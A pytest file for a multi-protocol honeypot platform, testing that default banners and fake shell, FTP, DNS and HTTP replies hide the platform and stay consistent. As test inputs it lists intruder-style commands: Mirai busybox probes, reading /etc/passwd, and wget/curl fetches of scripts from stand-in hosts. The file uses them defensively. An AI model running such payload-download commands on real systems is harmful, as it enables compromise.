"""Default honeypot responses must not identify the platform and must be self-consistent."""

import os
from unittest.mock import MagicMock

import paramiko
import pytest
from twisted.internet.testing import StringTransport
from twisted.names import dns

from honeypots.dns_honeypot.app import DNSHoneypot, _build_response
from honeypots.ftp_honeypot.app import FTPHoneypot, _FTPSession
from honeypots.http_honeypot.app import HTTPHoneypot
from honeypots.mysql_honeypot.app import MySQLHoneypot, _build_handshake_v10
from honeypots.smtp_honeypot.app import SMTPHoneypot, SMTPSession
from honeypots.ssh_honeypot.app import SSHHoneypot
from honeypots.telnet_honeypot.app import CustomTelnetProtocol, TelnetHoneypot

MARKERS = (b"honeypot", b"deception", b"odp")


def _telnet(username="root", **config):
    honeypot = TelnetHoneypot({"id": "t", "type": "telnet", "port": 1, **config})
    protocol = CustomTelnetProtocol(honeypot)
    protocol.username = username.encode()
    return honeypot, protocol


def _shell(protocol, command, username):
    return protocol._generate_response(command, username)


def _default_responses():
    """Collect what each honeypot sends to a client in its default configuration."""
    responses = []
    responses.append(_build_handshake_v10(MySQLHoneypot({"id": "m", "type": "mysql", "port": 1}).server_version))
    for query_type in (dns.A, dns.AAAA, dns.MX, dns.TXT, dns.NS, dns.SOA):
        for name in (b"example.com", b"version.bind", b"deep.sub.corp.example.org"):
            for record in _build_response(name, query_type):
                responses.append(str(record.payload).encode())
    _, protocol = _telnet("root")
    for command in ("uname -a", "hostname", "id", "whoami", "pwd", "cat /etc/passwd", "ls -la", "ps aux", "w", "who"):
        responses.append(_shell(protocol, command, "root").encode())
    # Commands that automated intruders send first, and their error paths.
    for command in (
        "busybox",
        "/bin/busybox MIRAI",
        "ls -la /",
        "ls /etc /tmp /nope",
        "cat /proc/mounts /proc/cpuinfo /proc/version /etc/hostname",
        "df; free; mount; nproc; ifconfig; netstat -tlnp; uptime",
        "wget http://198.51.100.1/x.sh",
        "wget http://loader.example.net/x.sh",
        "cd /tmp; curl -O http://198.51.100.1/y.bin",
        "wget; curl; tftp",
        "cd /nope; ./missing; nosuchcommand",
    ):
        responses.append(_shell(protocol, command, "root").encode())
    responses.append(protocol._prompt("root").encode())
    smtp = SMTPSession(SMTPHoneypot({"id": "s", "type": "smtp", "port": 1}))
    transport = StringTransport(peerAddress=MagicMock(host="192.0.2.1", port=1))
    smtp.makeConnection(transport)
    smtp.dataReceived(b"EHLO x\r\nHELP\r\n")
    smtp.setTimeout(None)
    responses.append(transport.value())
    ftp = FTPHoneypot({"id": "f", "type": "ftp", "port": 1})
    responses.append(ftp.banner.encode())
    control = MagicMock()
    control.getsockname.return_value = ("192.0.2.5", 21)
    ftp_session = _FTPSession(ftp, control, {"ip": "192.0.2.1", "port": 1})
    for command in (
        "FEAT", "SYST", "USER anonymous", "PASS x", "PWD", "CWD /var/www/html", "CWD /nope", "CDUP", "TYPE I",
        "OPTS UTF8 ON", "NOOP", "SIZE index.html", "SIZE nope", "PORT 1,2,3,4,5,6", "LIST", "STOR x", "RETR nope",
        "MKD d", "DELE f", "PASV", "EPSV", "SITE HELP", "QUIT",
    ):  # fmt: skip
        ftp_session.handle(command)
    ftp_session.close_data_listener()
    responses.extend(call.args[0] for call in control.send.call_args_list)
    responses.append(SSHHoneypot({"id": "h", "type": "ssh", "port": 1}).banner.encode())
    for response_type in ("default", "wordpress", "apache", "nginx"):
        http = HTTPHoneypot({"id": "w", "type": "http", "port": 1, "response_type": response_type})
        responses.extend(response.encode() for response in http.responses.values())
        # The landing page, every built-in decoy path, an unknown path, and a
        # malformed request line.
        for path in ["/", "/no-such-page-7f3a", *http.paths]:
            for method in ("GET", "POST", "HEAD"):
                responses.append(http._respond(method, path)[1].encode())
        responses.append(http._error_page(400).encode())
    return responses


def test_no_default_response_contains_a_platform_marker():
    for response in _default_responses():
        lowered = response.lower()
        for marker in MARKERS:
            assert marker not in lowered, f"{marker!r} found in {response[:120]!r}"


def test_mysql_announces_a_plausible_configurable_version():
    default = _build_handshake_v10(MySQLHoneypot({"id": "m", "type": "mysql", "port": 1}).server_version)
    custom = MySQLHoneypot({"id": "m", "type": "mysql", "port": 1, "server_version": "8.0.36"})

    assert b"5.7.42-0ubuntu0.18.04.1\x00" in default
    assert b"8.0.36\x00" in _build_handshake_v10(custom.server_version)


@pytest.mark.parametrize("value", ["", "bad version\x00", "x" * 61, None, "5.7 honeypot"])
def test_invalid_mysql_version_falls_back_to_default(value):
    honeypot = MySQLHoneypot({"id": "m", "type": "mysql", "port": 1, "server_version": value})

    assert honeypot.server_version == "5.7.42-0ubuntu0.18.04.1"


def test_telnet_root_identity_is_consistent():
    _, protocol = _telnet("root")

    assert _shell(protocol, "id", "root") == "uid=0(root) gid=0(root) groups=0(root)\n"
    assert _shell(protocol, "whoami", "root") == "root\n"
    assert _shell(protocol, "pwd", "root") == "/root\n"
    passwd = _shell(protocol, "cat /etc/passwd", "root")
    assert [line.split(":")[0] for line in passwd.splitlines()].count("root") == 1
    assert passwd.splitlines()[0] == "root:x:0:0:root:/root:/bin/bash"
    assert protocol._prompt("root") == "root@ubuntu-srv01:~# "


def test_telnet_unprivileged_identity_is_consistent():
    _, protocol = _telnet("admin")

    assert _shell(protocol, "id", "admin") == "uid=1000(admin) gid=1000(admin) groups=1000(admin)\n"
    assert _shell(protocol, "pwd", "admin") == "/home/admin\n"
    passwd = _shell(protocol, "cat /etc/passwd", "admin")
    assert "admin:x:1000:1000:admin,,,:/home/admin:/bin/bash" in passwd
    assert protocol._prompt("admin") == "admin@ubuntu-srv01:~$ "


def test_telnet_hostname_is_configurable_and_used_everywhere():
    honeypot, protocol = _telnet("root", hostname="db-prod-02")

    assert honeypot.hostname == "db-prod-02"
    assert _shell(protocol, "hostname", "root") == "db-prod-02\n"
    assert _shell(protocol, "uname -a", "root").startswith("Linux db-prod-02 ")
    assert protocol._prompt("root") == "root@db-prod-02:~# "


@pytest.mark.parametrize("value", ["bad host", "-leading", "a" * 64, "evil\r\nname", "", None])
def test_invalid_telnet_hostname_falls_back_to_default(value):
    honeypot, _ = _telnet("root", hostname=value)

    assert honeypot.hostname == "ubuntu-srv01"


def test_dns_answers_are_derived_from_the_queried_zone():
    mx = _build_response(b"www.corp.example.org", dns.MX)[0].payload
    ns = _build_response(b"corp.example.org.", dns.NS)[0].payload
    version = _build_response(b"version.bind", dns.TXT)[0].payload
    spf = _build_response(b"example.org", dns.TXT)[0].payload

    assert mx.name.name == b"mail.example.org"
    assert ns.name.name == b"ns1.example.org"
    assert version.data[0].startswith(b"9.")
    assert spf.data[0] == b"v=spf1 mx -all"


def test_dns_answer_addresses_are_configurable_and_not_loopback():
    default = DNSHoneypot({"id": "d", "type": "dns", "port": 1})
    custom = DNSHoneypot(
        {"id": "d", "type": "dns", "port": 1, "answer_address": "203.0.113.9", "answer_address_v6": "2001:db8::9"}
    )
    invalid = DNSHoneypot({"id": "d", "type": "dns", "port": 1, "answer_address": "::1", "answer_address_v6": "x"})

    assert default.answer_address == "10.20.30.40"
    assert not default.answer_address.startswith("127.")
    assert _build_response(b"a.example", dns.A, custom.answer_address)[0].payload.dottedQuad() == "203.0.113.9"
    assert custom.answer_address_v6 == "2001:db8::9"
    assert (invalid.answer_address, invalid.answer_address_v6) == ("10.20.30.40", "fd00:10:20:30::40")


def _assert_private(key_file):
    """Check that only the owner can read a key file.

    Windows has no group and other permission bits: a file there is protected by
    the access control list it inherits from its directory, which the mode does
    not show, so the check applies to POSIX systems only.
    """
    if os.name == "posix":
        assert key_file.stat().st_mode & 0o077 == 0, f"{key_file} must be private"


def _fingerprints(honeypot):
    return [key.get_fingerprint() for key in honeypot._host_keys]


def test_ssh_host_keys_are_stable_across_restarts_of_the_same_asset(tmp_path):
    config = {"id": "asset-1", "type": "ssh", "port": 1, "state_dir": str(tmp_path)}

    first = SSHHoneypot(config)
    second = SSHHoneypot(config)
    other = SSHHoneypot({**config, "id": "asset-2"})

    assert _fingerprints(first) == _fingerprints(second)
    assert _fingerprints(first) != _fingerprints(other)
    assert [type(key) for key in first._host_keys] == [paramiko.RSAKey, paramiko.ECDSAKey, paramiko.Ed25519Key]
    assert sorted(path.name for path in tmp_path.glob("*asset-1*")) == [
        "ssh_host_ecdsa_asset-1.key",
        "ssh_host_ed25519_asset-1.key",
        "ssh_host_rsa_asset-1.key",
    ]
    for key_file in tmp_path.iterdir():
        _assert_private(key_file)


def test_ssh_without_state_directory_uses_ephemeral_keys():
    config = {"id": "standalone", "type": "ssh", "port": 1}

    assert _fingerprints(SSHHoneypot(config)) != _fingerprints(SSHHoneypot(config))


def test_corrupt_ssh_host_key_is_replaced(tmp_path):
    config = {"id": "asset-1", "type": "ssh", "port": 1, "state_dir": str(tmp_path)}
    SSHHoneypot(config)
    (tmp_path / "ssh_host_rsa_asset-1.key").write_text("not a key")

    replaced = SSHHoneypot(config)

    assert _fingerprints(SSHHoneypot(config)) == _fingerprints(replaced)


def test_corrupt_ed25519_host_key_is_replaced_and_then_stable(tmp_path):
    config = {"id": "asset-1", "type": "ssh", "port": 1, "state_dir": str(tmp_path)}
    original = _fingerprints(SSHHoneypot(config))
    key_file = tmp_path / "ssh_host_ed25519_asset-1.key"
    key_file.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nnot a key\n-----END OPENSSH PRIVATE KEY-----\n")

    replaced = SSHHoneypot(config)

    assert len(replaced._host_keys) == 3
    assert _fingerprints(replaced) != original
    assert _fingerprints(SSHHoneypot(config)) == _fingerprints(replaced)
    _assert_private(key_file)


def test_ssh_runs_without_an_ed25519_key_when_one_cannot_be_created(monkeypatch):
    def unavailable(*args, **kwargs):
        raise paramiko.SSHException("unsupported")

    monkeypatch.setattr(paramiko.Ed25519Key, "from_private_key", unavailable)

    honeypot = SSHHoneypot({"id": "no-ed25519", "type": "ssh", "port": 1})

    assert [type(key) for key in honeypot._host_keys] == [paramiko.RSAKey, paramiko.ECDSAKey]


@pytest.mark.parametrize("key_type", ["ssh-ed25519", "ecdsa-sha2-nistp256", "rsa-sha2-256"])
def test_a_client_can_negotiate_each_host_key_type(key_type):
    import socket

    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    honeypot = SSHHoneypot({"id": "negotiate", "type": "ssh", "port": port, "host": "127.0.0.1"})
    honeypot.start()
    try:
        transport = paramiko.Transport(("127.0.0.1", port))
        transport.get_security_options().key_types = (key_type,)
        try:
            transport.start_client(timeout=10)
            offered = transport.get_remote_server_key()
        finally:
            transport.close()
    finally:
        honeypot.stop()

    expected = {
        "ssh-ed25519": paramiko.Ed25519Key,
        "ecdsa-sha2-nistp256": paramiko.ECDSAKey,
        "rsa-sha2-256": paramiko.RSAKey,
    }[key_type]
    assert isinstance(offered, expected)
    assert offered.get_base64() in {key.get_base64() for key in honeypot._host_keys}


def test_orchestrator_keeps_and_removes_host_keys_with_the_asset(tmp_path, monkeypatch):
    import socket

    from core.orchestrator import Orchestrator

    monkeypatch.setenv("DATABASE_URL", f"sqlite:///{tmp_path / 'odp.db'}")
    for name in ("HONEYPOT_TCP_PORT_RANGE", "HONEYPOT_BIND_HOST"):
        monkeypatch.delenv(name, raising=False)
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    first = Orchestrator()
    asset = first.deploy_asset("ssh", {"host": "127.0.0.1", "port": port})
    before = _fingerprints(first.honeypot_factory.get_honeypot(asset["id"]))
    first.shutdown()

    second = Orchestrator()
    try:
        second.restore_assets()
        assert _fingerprints(second.honeypot_factory.get_honeypot(asset["id"])) == before
        assert "state_dir" not in second.get_asset_status(asset["id"])["config"]

        second.remove_asset(asset["id"])
        assert list((tmp_path / "runtime").glob(f"*_{asset['id']}.key")) == []
    finally:
        second.shutdown()
